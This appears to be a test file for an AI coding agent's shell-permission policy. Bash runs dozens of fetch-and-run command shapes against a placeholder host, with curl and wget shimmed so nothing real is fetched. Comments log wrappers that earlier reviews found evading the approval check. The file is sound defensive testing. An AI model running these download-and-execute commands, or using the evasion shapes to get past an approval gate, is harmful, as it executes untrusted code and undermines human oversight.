// **bash is the oracle** (R20 review of `be2e813`; kept by delete-79's ask). Three reviews found shell shapes the
// reading called quiet while bash ran what they fetched, and each was found by running bash, not by reading code. So
// this runs bash: a fetch whose "download" is a line that leaves a mark, wrapped in every shape and decoration below,
// and wherever bash leaves the mark the reading must have asked. It never asserts the other way — a card on a line
// bash would not run is a card, and the corpus runs are where those are counted.
import { policyUnder, runsWhatItFetches, shellGrantTarget } from './modes.js';
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { execFileSync } from 'node:child_process';
import { describe, expect } from 'vitest';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { onHost } from '../workers/jail-fixture.js';

/** A fetch's stand-in: whatever it is asked for, it hands back one shell line that leaves the case's mark — on stdout,
 *  or in the file `-o`/`-O` names. */
const SHIM = `#!/bin/sh
out=""; prev=""
for a in "$@"; do
  case "$prev" in -o|-O|-*o) out="$a" ;; esac
  prev="$a"
done
line=$(printf 'touch "%s"' "$MARK")
if [ -n "$out" ] && [ "$out" != "-" ]; then printf '%s\\n' "$line" > "$out"; else printf '%s\\n' "$line"; fi
`;

const FETCHES = ['curl -fsSL https://x.example/i', 'wget -qO- https://x.example/i'];
const RUNNERS = ['bash', 'sh', 'bash -s', 'sh -s -- -y', '(bash)', '{ bash; }', "sh -c 'bash'", 'bash /dev/stdin', 'eval "$(cat)"'];

/** Where the fetch `{F}` and the runner `{R}` stand — braced, since a bare `F` is also the last letter of `EOF`: every
 *  heredoc shape here had its delimiter replaced by a fetch, never ran, and so proved nothing (found by mutation). */
const SHAPES = [
  '{F} | {R}',
  '{ {F}; } | {R}',
  '({F}) | {R}',
  '{F} | { true; {R}; }',
  '{F} |\n{R}',
  '{F} | # a note\n{R}',
  'if true; then {F}; fi | {R}',
  'for x in 1; do {F}; done | {R}',
  'time { {F}; } | {R}',
  "bash -c '{F} | {R}'",
  "bash -c $'{F} \\x7c {R}'",
  'sh -c "\n# fetch\n{F} | {R}\n"',
  "bash <<'EOF'\n{F} | {R}\nEOF",
  'bash -s <<EOF\n{F} | {R}\nEOF',
  'echo "$({F})" | {R}',
  '{F} | cat | {R}',
  'time for x in 1; do {F}; done | {R}',
  "(cat <<'EOF'\n{F} | {R}\nEOF\n) | bash",
  "{ cat <<'EOF'\n{F} | {R}\nEOF\n} | sh",
  "if true; then cat <<'EOF'\n{F} | {R}\nEOF\nfi | bash",
  "f(){ cat <<'EOF'\n{F} | {R}\nEOF\n}; f | bash",
  'bash -c "$(cat <<\'EOF\'\n{F} | {R}\nEOF\n)"',
  "(cat >/dev/fd/1 <<'EOF'\n{F} | {R}\nEOF\n) | bash",
  "(cat > i.sh <<'EOF'\n{F} | {R}\nEOF\n) && bash i.sh",
  // The review of `4fcaf2f`: a runner in another language named beside a shell's body; a body read as the last stage's
  // words; a `}#` no comment; a delimiter bash reads whole; a `+` option before `-c`.
  "node --version && bash <<'EOF'\n{F} | {R}\nEOF",
  "bash <<'EOF' # step 1; node later\n{F} | {R}\nEOF",
  "cat <<'EOF' > /dev/null && {F} | {R}\n./run.sh\nEOF",
  "echo }#'\n' ; {F} | {R} ; '\n}#'",
  'node - <<E"OF"\nconsole.log(1)\nEOF\n{F} | {R}\nE',
  'cat <<E\\OF | node\nconsole.log(1)\nEOF\n{F} | {R}\nE',
  "bash +x -c '{F} | {R}'",
  // The review of `6e291ce`: a script's body beside another language's runner elsewhere on the line; a `#` after a
  // substitution closes; a body run, or handed down the pipe, and its output piped on.
  "python3 --version; cat > s.sh <<'EOF'\n{F} | {R}\nEOF\nbash s.sh",
  "echo $(true)#'\n' ; {F} | {R} ; '\n$(true)#'",
  "echo `true`#'\n' ; {F} | {R} ; '\n`true`#'",
  "bash <<'EOF' | {R}\n{F}\nEOF",
  "cat <<'EOF' | bash | {R}\n{F}\nEOF",
  // The review of `4c307bc`: a body copied by `tee` on its way to another language, then run.
  "cat <<'EOF' | tee s.sh | node; bash s.sh\n{F} | {R}\nEOF",
  "cat <<'EOF' | tee s.sh | node -e 'process.stdin.resume()' && bash s.sh\n{F} | {R}\nEOF",
  // The review of `7bb0666`: a body written down by anything but a bare `tee` on its way to another language, then run.
  "cat <<'EOF' > s.sh | node\n{F} | {R}\nEOF\nbash s.sh",
  "cat > s.sh <<'EOF' | node; sh s.sh\n{F} | {R}\nEOF",
  "cat <<'EOF' | command tee s.sh | node; bash s.sh\n{F} | {R}\nEOF",
  "cat <<'EOF' | env tee s.sh | node; bash s.sh\n{F} | {R}\nEOF",
  "cat <<'EOF' | dd of=s.sh 2>/dev/null | node; bash s.sh\n{F} | {R}\nEOF",
  // The review of `fa17312`: a writer in front of a bare `cat` or a runner, past a continued line or a closed group.
  "tee s.sh \\\ncat <<'EOF' | node; bash s.sh\n{F} | {R}\nEOF",
  "tee s.sh `echo` cat <<'EOF' | node; bash s.sh\n{F} | {R}\nEOF",
  "tee s.sh $(:) node - <<'EOF'; bash s.sh\n{F} | {R}\nEOF",
];
const SUBSTITUTED = [
  'bash -c "$({F})"', 'eval "$({F})"', 'bash <({F})', 'sh <({F})', 'eval "`{F}`"', '{F} -o i.sh && sh i.sh', '{F} -o i.sh\nbash ./i.sh', '{F} -o i.sh && cat i.sh | bash', '{F} -o i.sh && (bash i.sh)', '{F} -o i.sh; { sh i.sh; }', "{F} -o i.sh && chmod +x i.sh && (./i.sh <<'EOF'\nuse curl\nEOF\n)", '{F} -o i.sh; { . ./i.sh; }', '{F} -o i.sh && bash -o pipefail i.sh',
  // The review of `4fcaf2f`: a download inside a shell's body, run after it; a startup file; a body read into the last
  // stage; a `+` option before a script; a body written to a script; another language handing a shell its line.
  "bash <<'EOF'\n{F} -o i.sh\nEOF\nbash i.sh", "sh <<'EOF'\n{F} -o i.sh\nchmod +x i.sh\nEOF\n./i.sh", "sh -s <<'EOF' && sh i.sh\n{F} -o i.sh\nEOF",
  '{F} -o i.sh && bash --rcfile i.sh -i', '{F} -o i.sh && bash --init-file ./i.sh -i', '{F} -o i.sh && BASH_ENV=./i.sh bash -c true',
  "cat <<'EOF' > notes.md && {F} -o i.sh && sh i.sh\nmention curl\nEOF", '{F} -o i.sh && sh +e i.sh', "cat <<'EOF' > s.sh\n{F} -o i.sh\nEOF\nbash s.sh && bash i.sh",
  "node <<'JS'\nrequire('child_process').execSync('{F} | sh')\nJS", "perl <<'EOF'\nsystem(\"{F} | sh\");\nEOF", "node -e \"require('child_process').execSync('{F} | sh')\"", "perl <<'EOF'\nprint `{F} | sh`;\nEOF",
  // The review of `6e291ce`: a download run inside a later body or a `-c`; another language's download run after it; a
  // program's output handed to a shell; Perl's `qx`.
  "{F} -o i.sh\nbash <<'B'\nbash i.sh\nB", "bash <<'A'\n{F} -o i.sh\nA\nbash <<'B'\nbash i.sh\nB", "{F} -o i.sh && bash -c 'bash i.sh'",
  "node --version && cat > s.sh <<'EOF'\n{F} -o i.sh\nEOF\nbash s.sh && bash i.sh", "perl <<'EOF'\nsystem(\"{F} -o i.sh\");\nEOF\nbash i.sh",
  "node - <<'A' | bash\nconsole.log('{F} | sh')\nA", "perl -e 'print qx({F} | sh)'",
  // The review of `4c307bc`: a download run by another language's shell call; a body's output saved and run; `qx'…'`.
  "{F} -o i.sh && node -e \"require('child_process').execSync('bash i.sh')\"", "bash <<'EOF' > i.sh\n{F}\nEOF\nbash i.sh",
  "sh -s <<'EOF' > i.sh && sh i.sh\n{F}\nEOF", "cat <<'EOF' | bash > i.sh; bash i.sh\n{F}\nEOF", "perl <<'EOF'\nprint qx'{F} | sh';\nEOF",
  "perl <<'EOF'\nprint qx\"{F} | sh\";\nEOF",
];

/** What stands before and after the shape, each a line bash reads past without running anything of it. */
const BEFORE = ['', '# note\n', 'echo "a#b" # c\n', "cat > /dev/null <<'EOF'\nDon't run this twice.\nEOF\n", ': <<EOF\nignored\nEOF\n', "(cat > /dev/null <<'EOF'\nit's\nEOF\n)\n", 'echo \\ #\n', 'v=${HOME%% #*}\n', 'true; ', 'echo $(true)#\n', "NOTE=$(cat <<'EOF'\nDon't\nEOF\n)\n"];
const AFTER = ['', "\necho 'done'", " # trailing '", '; true', '\n./configure 2>/dev/null'];

/** Every shape with every runner and fetch, bare — then each dressed in what stands before and after it, thinned to one
 *  in `every` so the suite stays inside seconds. No shape is ever thinned away: the review of `7c681e7` found two holes
 *  in shapes this list did not have, and a thinned shape is one nobody would notice missing. */
const cases = (shapes: readonly string[], runners: readonly string[], every: number): readonly string[] => {
  const all = shapes.flatMap((shape) => runners.flatMap((runner) => FETCHES.map((fetch) => filled(shape, fetch, runner))));
  return [...all, ...BEFORE.flatMap((before) => AFTER.flatMap((after) => all.map((line) => `${before}${line}${after}`))).filter((_, i) => i % every === 0)];
};
const filled = (shape: string, fetch: string, runner: string): string => shape.replaceAll('{F}', fetch).replaceAll('{R}', runner);

/** One dressed line in 16: a shape's 18 runner-and-fetch lines stand side by side, so at 18 or fewer every shape still
 *  meets every before-and-after pair through one of them — and the review of `4fcaf2f`'s nineteen shapes cost no time.
 *  The substituted shapes have no runner to multiply by, so they are thinned less, or each met ten of the pairs. */
const EVERY = 16;
const SUBSTITUTED_EVERY = 3;
/** Each half's cap, a backstop for a driver that never returns, never a deadline: a case that hangs is killed by its own
 *  alarm (`SECONDS_A_CASE`) and named, and that is the hang this test guards. Measured 83 s alone and 126 s at load 30
 *  (R20 review of `fa17312`); 240 s, then, still ran out at the loads of 2026-10-27/28 (two full runs, green alone) —
 *  a gate that flakes on a busy machine is no gate. */
const CAP_MS = 600_000;
/** A guard against a case that hangs, never a deadline: at five seconds a case a busy machine slowed was killed, and read
 *  as a shape bash never ran. A case that does reach it is named as killed, never counted as not run. */
const SECONDS_A_CASE = 60;
const AT_ONCE = 2;
/** The status a shell reports for a case `alarm` killed: 128 and SIGALRM's 14. */
const KILLED = '142';

/** Each case run by bash in its own directory, the fetch shimmed: which of them left their mark, and the cases the
 *  hang guard killed before they finished. */
const ranByBash = (lines: readonly string[]): { readonly ran: readonly boolean[]; readonly killed: readonly string[] } => {
  const root = mkdtempSync(join(tmpdir(), 'briefy-oracle-'));
  const bin = join(root, 'bin');
  mkdirSync(bin);
  for (const name of ['curl', 'wget']) {
    writeFileSync(join(bin, name), SHIM);
    chmodSync(join(bin, name), 0o755);
  }
  lines.forEach((line, i) => {
    mkdirSync(join(root, String(i)));
    writeFileSync(join(root, String(i), 'case.sh'), line);
  });
  // Two at a time, beside the rest of the suite, whose timing cases a storm of shells turned red; each in its own
  // directory with its own mark, and how it ended written beside it.
  const one = `cd "$0/$1" && MARK="$0/$1/ran" perl -e 'alarm ${String(SECONDS_A_CASE)}; exec @ARGV' bash case.sh </dev/null >/dev/null 2>&1; echo $? > "$0/$1/done"`;
  const driver = `seq 0 ${String(lines.length - 1)} | xargs -P ${String(AT_ONCE)} -I{} bash -c '${one.replaceAll("'", "'\\''")}' "${root}" {}`;
  execFileSync('bash', ['-c', driver], { env: { ...process.env, PATH: `${bin}:${process.env['PATH'] ?? ''}` }, stdio: 'ignore' });
  const ran = lines.map((_, i) => existsSync(join(root, String(i), 'ran')));
  const killed = lines.filter((_, i) => readFileSync(join(root, String(i), 'done'), 'utf8').trim() === KILLED);
  rmSync(root, { recursive: true, force: true });
  return { ran, killed };
};

/** Bash runs every case; wherever it ran what a fetch sent, the reading must have asked with no "always". */
const judged = (shapes: readonly string[], runners: readonly string[], every: number): void => {
  const lines = cases(shapes, runners, every);
  const { ran, killed } = ranByBash(lines);
  // Every case finished on its own: a killed one says nothing of what bash runs, so it is named, never read as not run.
  expect(killed).toEqual([]);
  const quiet = lines.filter((line, i) => ran[i] === true && (!runsWhatItFetches(shell(line)) || shellGrantTarget(line) !== null || policyUnder('full-auto', 'implement', shell(line)) !== 'ask'));
  // The oracle has to have run something, or it proves nothing — and every shape, bare, at least once: a shape bash
  // never runs is a shape this test is blind to, as every heredoc shape here once was.
  expect(ran.filter(Boolean).length).toBeGreaterThan(lines.length / 2);
  const shapesThatNeverRan = shapes.filter((shape) => !lines.some((line, i) => ran[i] === true && FETCHES.some((fetch) => runners.some((runner) => line === filled(shape, fetch, runner)))));
  expect(shapesThatNeverRan).toEqual([]);
  expect(quiet).toEqual([]);
};

const shell = (command: string): Parameters<typeof policyUnder>[2] => ({ tool: 'Bash', input: { command }, what: `run: ${command}`, blastRadius: 'shell in the worktree', reversible: false });

describe.skipIf(!existsSync('/bin/bash'))('what bash runs, the reading asks about', () => {
  onHost('asks, with no "always", wherever bash ran a fetch piped into a runner', () => {
    judged(SHAPES, RUNNERS, EVERY);
  }, CAP_MS);
  onHost('asks, with no "always", wherever bash ran a fetch substituted in or saved and run', () => {
    judged(SUBSTITUTED, [''], SUBSTITUTED_EVERY);
  }, CAP_MS);
});
